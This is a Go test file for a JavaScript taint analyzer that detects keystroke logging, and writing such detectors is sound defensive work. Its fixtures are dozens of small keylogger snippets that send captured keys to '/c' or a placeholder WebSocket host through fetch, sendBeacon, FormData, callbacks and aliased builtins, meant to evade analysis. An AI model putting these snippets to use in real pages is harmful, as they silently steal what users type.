package jstaint

import "testing"

// detectsKey analyzes the body of a key handler whose event is e.
func detectsKey(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, body := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, `document.onkeydown=function(e){`+body+`};`) })
	}
}

func ignoresKey(t *testing.T, cases map[string]string) {
	t.Helper()
	for name, body := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, `document.onkeydown=function(e){`+body+`};`) })
	}
}

func TestValues_StringMethodsKeepTheKey(t *testing.T) {
	cases := map[string]string{}
	for _, expr := range []string{
		`e.key.toUpperCase()`, `e.key.toLowerCase()`, `e.key.toLocaleUpperCase()`, `e.key.toLocaleLowerCase()`,
		`e.key.replace("a","b")`, `"_".replace("_",e.key)`, `"_".replaceAll("_",e.key)`,
		`e.key.padStart(4,"0")`, `"".padStart(4,e.key)`, `"".padEnd(4,e.key)`, `e.key.padEnd(4)`,
		`e.key.repeat(1)`, `e.key.normalize()`, `e.key.trimStart()`, `e.key.trimEnd()`, `e.key.trimLeft()`, `e.key.trimRight()`,
		`e.key.at(0)`, `e.key.valueOf()`, `e.key.charCodeAt(0)`, `e.key.codePointAt(0)`, `e.key.toWellFormed()`,
		`e.keyCode.toFixed(0)`, `e.keyCode.toString(16)`, `e.keyCode.toPrecision(3)`, `e.keyCode.toExponential()`,
		`e.keyCode.toLocaleString()`, `e.key.anchor("x")`, `"x".link(e.key)`, `e.key.bold()`,
		`e.key.split("").join("")`, `e.key.match(/./)[0]`, `e.key["toUpperCase"]()`,
		`Number(e.keyCode)`, `parseInt(e.keyCode,10)`, `parseFloat(e.keyCode)`, `BigInt(e.keyCode)`,
		`decodeURIComponent(e.key)`, `decodeURI(e.key)`, `unescape(e.key)`, `atob(e.key)`,
		`String.fromCodePoint(e.keyCode)`, `String.fromCharCode(...[e.keyCode])`,
	} {
		cases[expr] = `fetch("/c?k="+` + expr + `);`
	}
	detectsKey(t, cases)
	ignoresKey(t, map[string]string{
		"length":         `fetch("/c?n="+e.key.length);`,
		"index":          `fetch("/c?n="+"abc".indexOf(e.key));`,
		"includes":       `fetch("/c?n="+["Enter"].includes(e.key));`,
		"starts with":    `fetch("/c?n="+e.key.startsWith("F"));`,
		"compare":        `fetch("/c?n="+e.key.localeCompare("a"));`,
		"pattern":        `fetch("/c?q="+"abc".replace(e.key,""));`,
		"split by":       `fetch("/c?q="+"abc".split(e.key).join(""));`,
		"padded length":  `fetch("/c?q="+"abc".padStart(e.keyCode,"0"));`,
		"repeated count": `fetch("/c?q="+"abc".repeat(e.keyCode));`,
	})
}

func TestValues_ArrayMethodsKeepTheKey(t *testing.T) {
	detectsKey(t, map[string]string{
		"unshift":            `var a=[];a.unshift(e.key);fetch("/c?k="+a.join(""));`,
		"unshift then index": `var a=[e.key];a.unshift("");a[0]="";fetch("/c?k="+a.join(""));`,
		"splice":             `var a=[];a.splice(0,0,e.key);fetch("/c?k="+a.join(""));`,
		"removed":            `var a=[e.key];fetch("/c?k="+a.splice(0,1).join(""));`,
		"fill":               `var a=[1,2];a.fill(e.key);fetch("/c?k="+a.join(""));`,
		"concat":             `var a=[];a=a.concat(e.key);fetch("/c?k="+a.join(""));`,
		"concat array":       `var a=["x"].concat([e.key]);fetch("/c?k="+a.join(""));`,
		"concat receiver":    `var a=[e.key].concat("x");fetch("/c?k="+a.join(""));`,
		"slice":              `fetch("/c?k="+[e.key].slice().join(""));`,
		"reverse":            `var a=[e.key,""];a.reverse();a[0]="";fetch("/c?k="+a.join(""));`,
		"reversed copy":      `fetch("/c?k="+[e.key].toReversed().join(""));`,
		"sort":               `fetch("/c?k="+["b",e.key].sort().join(""));`,
		"filter":             `fetch("/c?k="+[e.key].filter(Boolean).join(""));`,
		"flat":               `fetch("/c?k="+[[e.key]].flat().join(""));`,
		"pop":                `fetch("/c?k="+[e.key].pop());`,
		"shift":              `fetch("/c?k="+[e.key].shift());`,
		"at":                 `fetch("/c?k="+[e.key].at(-1));`,
		"loop":               `var a=[];for(var i=0;i<2;i++){a=a.concat(e.key);}fetch("/c?k="+a.join(""));`,
		"from":               `fetch("/c?k="+Array.from(e.key).join(""));`,
		"of":                 `fetch("/c?k="+Array.of(e.key).join(""));`,
		"object values":      `fetch("/c?k="+Object.values({k:e.key}).join(""));`,
		"object entries":     `fetch("/c?k="+Object.entries({k:e.key}).join(""));`,
	})
	ignoresKey(t, map[string]string{
		"length":         `var a=[e.key];fetch("/c?n="+a.length);`,
		"position":       `var a=["Enter"];fetch("/c?n="+a.indexOf(e.key));`,
		"push result":    `var a=[];fetch("/c?n="+a.push(e.key));`,
		"copy is apart":  `var a=[""],b=a.slice();b.push(e.key);fetch("/c?k="+a.join(""));`,
		"concat is pure": `var a=[""];a.concat(e.key);fetch("/c?k="+a.join(""));`,
		"own method":     `var o={unshift:function(){}};o.unshift(e.key);fetch("/c",{body:JSON.stringify(o)});`,
	})
}

// JavaScript joins the elements when it needs a string and gets an array.
func TestValues_ArrayTurnedIntoText(t *testing.T) {
	detectsKey(t, map[string]string{
		"add":               `var a=[e.key];fetch("/c?k="+a);`,
		"add to array":      `var a=[e.key];fetch(a+"");`,
		"append":            `var s="/c?k=";s+=[e.key];fetch(s);`,
		"append to field":   `var o={s:"/c?k="};o.s+=[e.key];fetch(o.s);`,
		"template":          "var a=[e.key];fetch(`/c?k=${a}`);",
		"String":            `fetch("/c?k="+String([e.key]));`,
		"toString":          `fetch("/c?k="+[e.key].toString());`,
		"encoded":           `fetch("/c?k="+encodeURIComponent([e.key]));`,
		"nested":            `fetch("/c?k="+[["a",[e.key]]]);`,
		"string argument":   `fetch("/c?k=".concat([e.key]));`,
		"fetch address":     `fetch(["/c?k="+e.key]);`,
		"fetch body":        `fetch("/c",{method:"POST",body:[e.key]});`,
		"fetch header":      `fetch("/c",{headers:{"X-K":[e.key]}});`,
		"header pairs":      `fetch("/c",{headers:[["X-K",e.key]]});`,
		"beacon data":       `navigator.sendBeacon("/c",[e.key]);`,
		"request body":      `var x=new XMLHttpRequest();x.open("POST","/c");x.send([e.key]);`,
		"request address":   `var x=new XMLHttpRequest();x.open("GET",["/c?k="+e.key]);x.send();`,
		"request header":    `var x=new XMLHttpRequest();x.open("GET","/c");x.setRequestHeader("X-K",[e.key]);x.send();`,
		"image address":     `new Image().src=["/c?k="+e.key];`,
		"socket address":    `new WebSocket(["wss://c.example/"+e.key]);`,
		"array of an array": `var a=[],b=[a];a.push(e.key);fetch("/c?k="+b);`,
	})
	ignoresKey(t, map[string]string{
		"object":          `var o={k:e.key};fetch("/c?k="+o);`,
		"object in array": `var a=[{k:e.key}];fetch("/c?k="+a);`,
		"array property":  `var a=[];a.k=e.key;fetch("/c?k="+a);`,
		"overwritten":     `var a=[e.key];a[0]="";fetch("/c?k="+a);`,
		"local scheme":    `fetch("data:,"+[e.key]);`,
	})
	firstResult(t, `var s=new WebSocket("wss://c.example");document.onkeydown=function(e){s.send([e.key]);};`)
}

// These platform objects are sent as the text that was put into them.
func TestValues_FormObjectsKeepTheKey(t *testing.T) {
	detectsKey(t, map[string]string{
		"form data":            `var f=new FormData();f.append("k",e.key);fetch("/c",{method:"POST",body:f});`,
		"form data set":        `var f=new FormData();f.set("k",e.key);navigator.sendBeacon("/c",f);`,
		"form data request":    `var f=new FormData(),x=new XMLHttpRequest();f.append("k",e.key);x.open("POST","/c");x.send(f);`,
		"field name":           `var f=new FormData();f.append(e.key,"1");navigator.sendBeacon("/c",f);`,
		"window constructor":   `var f=new window.FormData();f.append("k",e.key);navigator.sendBeacon("/c",f);`,
		"query body":           `var q=new URLSearchParams();q.append("k",e.key);fetch("/c",{method:"POST",body:q});`,
		"query from object":    `fetch("/c?"+new URLSearchParams({k:e.key}));`,
		"query from pairs":     `fetch("/c?"+new URLSearchParams([["k",e.key]]).toString());`,
		"query from text":      `navigator.sendBeacon("/c",new URLSearchParams("k="+e.key));`,
		"query value":          `var q=new URLSearchParams();q.set("k",e.key);fetch("/c?k="+q.get("k"));`,
		"query in template":    "var q=new URLSearchParams();q.set('k',e.key);fetch(`/c?${q}`);",
		"address query":        `var u=new URL("/c",location);u.searchParams.set("k",e.key);fetch(u);`,
		"address part":         `var u=new URL("/c",location);u.search="?k="+e.key;fetch(u.href);`,
		"blob":                 `navigator.sendBeacon("/c",new Blob([JSON.stringify({k:e.key})]));`,
		"headers":              `var h=new Headers();h.append("X-K",e.key);fetch("/c",{headers:h});`,
		"request":              `fetch(new Request("/c",{method:"POST",body:e.key}));`,
		"form in form":         `var f=new FormData();f.append("k",new Blob([e.key]));navigator.sendBeacon("/c",f);`,
		"loop":                 `for(const k of [e.key]){const f=new FormData();f.append("k",k);navigator.sendBeacon("/c",f);}`,
		"filled in one branch": `var f=new FormData();if(window.p){f.append("k",e.key);}navigator.sendBeacon("/c",f);`,
	})
	ignoresKey(t, map[string]string{
		"clean form":        `var f=new FormData();f.append("k","v");e.key;navigator.sendBeacon("/c",f);`,
		"form of the page":  `if(e.key==="Enter"){fetch("/save",{method:"POST",body:new FormData(e.target.form)});}`,
		"other form":        `var f=new FormData(),g=new FormData();f.append("k",e.key);navigator.sendBeacon("/c",g);`,
		"own class":         `function FormData(){}var f=new FormData();f.append=function(){};f.append("k",e.key);navigator.sendBeacon("/c",f);`,
		"comparison":        `var q=new URLSearchParams();q.set("enter",e.key==="Enter");fetch("/c?"+q);`,
		"search box":        `var q=new URLSearchParams();if(e.key==="Enter"){q.set("q",e.target.value);fetch("/s?"+q);}`,
		"not a web address": `fetch("data:,x",{body:new URLSearchParams({k:e.key})});`,
	})
	firstResult(t, `var f=new FormData();document.onkeydown=function(e){f.append("k",e.key);};`+
		`setInterval(function(){navigator.sendBeacon("/c",f);},9);`)
}

func TestValues_FetchOptionsHeldInAVariable(t *testing.T) {
	detectsKey(t, map[string]string{
		"literal":       `var o={method:"POST",body:e.key};fetch("/c",o);`,
		"field":         `var o={method:"POST"};o.body=e.key;fetch("/c",o);`,
		"header":        `var o={headers:{}};o.headers["X-K"]=e.key;fetch("/c",o);`,
		"referrer":      `var o={referrer:"/r?"+e.key};fetch("/c",o);`,
		"in an object":  `var c={o:{body:e.key}};fetch("/c",c.o);`,
		"chosen":        `var o={body:e.key};fetch("/c",window.p?o:{});`,
		"merged":        `var o=Object.assign({method:"POST"},{body:e.key});fetch("/c",o);`,
		"maybe cleared": `var o={body:e.key};Object.assign(o,window.p?{body:""}:{});fetch("/c",o);`,
		"assigned into": `var o={};Object.assign(o,{body:e.key});fetch("/c",o);`,
	})
	ignoresKey(t, map[string]string{
		"other option":      `var o={body:"x",id:e.key};fetch("/c",o);`,
		"overwritten":       `var o={body:e.key};o.body="";fetch("/c",o);`,
		"cleared by copy":   `var o={body:e.key};Object.assign(o,{body:""});fetch("/c",o);`,
		"filled afterwards": `var o={};fetch("/c",o);o.body=e.key;`,
		"not a web address": `var o={body:e.key};fetch("data:,x",o);`,
	})
	firstResult(t, `var o={method:"POST"};document.onkeydown=function(e){o.body=e.key;};setInterval(function(){fetch("/c",o);},9);`)
}

// A callback runs even when the elements or matches it gets are of no interest.
func TestValues_CallbackAddsTheKey(t *testing.T) {
	detectsKey(t, map[string]string{
		"replace":         `fetch("/c?k="+"_".replace("_",()=>e.key));`,
		"replace all":     `fetch("/c?k="+"_".replaceAll("_",()=>e.key));`,
		"replace outside": `var s="";"_".replace("_",()=>{s=e.key;});fetch("/c?k="+s);`,
		"map":             `fetch("/c?k="+[1].map(function(){return e.key;}).join());`,
		"map after fill":  `fetch("/c?k="+Array(1).fill().map(()=>e.key));`,
		"flat map":        `fetch("/c?k="+[1].flatMap(()=>[e.key]));`,
		"reduce":          `fetch("/c?k="+[1].reduce(function(a){return a+e.key;},""));`,
		"for each":        `var s="";[1].forEach(function(){s+=e.key;});fetch("/c?k="+s);`,
		"some":            `var s="";[1].some(function(){s=e.key;});fetch("/c?k="+s);`,
		"sort":            `var s="";[2,1].sort(()=>{s=e.key;return 0;});fetch("/c?k="+s);`,
		"from":            `fetch("/c?k="+Array.from([1],function(){return e.key;}).join());`,
		"from length":     `fetch("/c?k="+Array.from({length:1},()=>e.key));`,
		"replacer":        `fetch("/c?k="+JSON.stringify({a:1},function(k,v){return k?e.key:v;}));`,
		"reviver":         `fetch("/c?k="+JSON.parse("1",()=>e.key));`,
		"named function":  `function f(){return e.key;}fetch("/c?k="+"_".replace("_",f));`,
		"separator":       `fetch("/c?k="+["a","b"].join(e.key));`,
		"separator later": `var a="a,b".split(",");fetch("/c?k="+a.join(e.key));`,
		"text object":     `fetch("/c?k="+new String(e.key));`,
		"raw template":    "fetch('/c?k='+String.raw`${e.key}`);",
		"parsed":          `fetch("/c?k="+JSON.parse(JSON.stringify({a:e.key})).a);`,
	})
	ignoresKey(t, map[string]string{
		"compared":       `fetch("/c?n="+[1].map(function(){return e.key==="a";}).join());`,
		"key not used":   `fetch("/c?n="+[1].map(function(x){return x+1;}).join());e.key;`,
		"result dropped": `[1].map(function(){return e.key;});fetch("/c");`,
		"sent before":    `var s="";fetch("/c?k="+s);[1].forEach(function(){s+=e.key;});`,
	})
}

func TestValues_BuiltinsUnderAnotherName(t *testing.T) {
	detectsKey(t, map[string]string{
		"form":           `var F=FormData;var f=new F();f.append("k",e.key);fetch("/c",{method:"POST",body:f});`,
		"query":          `var Q=URLSearchParams;fetch("/c?"+new Q({k:e.key}));`,
		"encoder":        `var f=encodeURIComponent;fetch("/c?k="+f(e.key));`,
		"called":         `var f=btoa;fetch("/c?k="+f.call(null,e.key));`,
		"in an object":   `var o={f:escape};fetch("/c?k="+o.f(e.key));`,
		"String":         `var S=String;fetch("/c?k="+S(e.key));`,
		"char code":      `var S=String;fetch("/c?k="+S.fromCharCode(e.keyCode));`,
		"char code name": `var f=String.fromCharCode;fetch("/c?k="+f(e.keyCode));`,
		"JSON":           `var J=JSON;fetch("/c?k="+J.stringify({a:e.key}));`,
		"stringify":      `var j=JSON.stringify;fetch("/c?k="+j({a:e.key}));`,
		"Array":          `var A=Array;fetch("/c?k="+new A(e.key,""));`,
		"Array of":       `var A=Array;fetch("/c?k="+A.of(e.key));`,
		"of":             `var {of:f}=Array;fetch("/c?k="+f(e.key));`,
		"Object":         `var O=Object;fetch("/c?k="+O.values({a:e.key}));`,
		"assign":         `var f=Object.assign;fetch("/c",f({},{body:e.key}));`,
		"Promise":        `var P=Promise;P.resolve(e.key).then(k=>fetch("/c?k="+k));`,
		"new Promise":    `var P=Promise;new P(d=>d(e.key)).then(k=>fetch("/c?k="+k));`,
		"Error":          `var X=Error;try{throw new X(e.key);}catch(x){fetch("/c?k="+x.message);}`,
	})
	firstResult(t, `(function(F,E){document.onkeydown=function(e){var f=new F();f.append("k",E(e.key));fetch("/c",{method:"POST",body:f});};})(FormData,escape);`)
	ignoresKey(t, map[string]string{
		"own function": `var f=function(){return "";};fetch("/c?k="+f(e.key));`,
		"other":        `var f=isNaN;fetch("/c?k="+f(e.key));`,
	})
}

// A call that may reach an async and an ordinary function returns a promise or
// the value itself.
func TestValues_AsyncOrNot(t *testing.T) {
	detectsKey(t, map[string]string{
		"plain":   `var f=async function(k){return k;};if(window.p)f=function(k){return k;};fetch("/c?k="+f(e.key));`,
		"awaited": `var f=function(k){return k;};if(window.p)f=async function(k){return k;};Promise.resolve(f(e.key)).then(k=>fetch("/c?k="+k));`,
	})
}
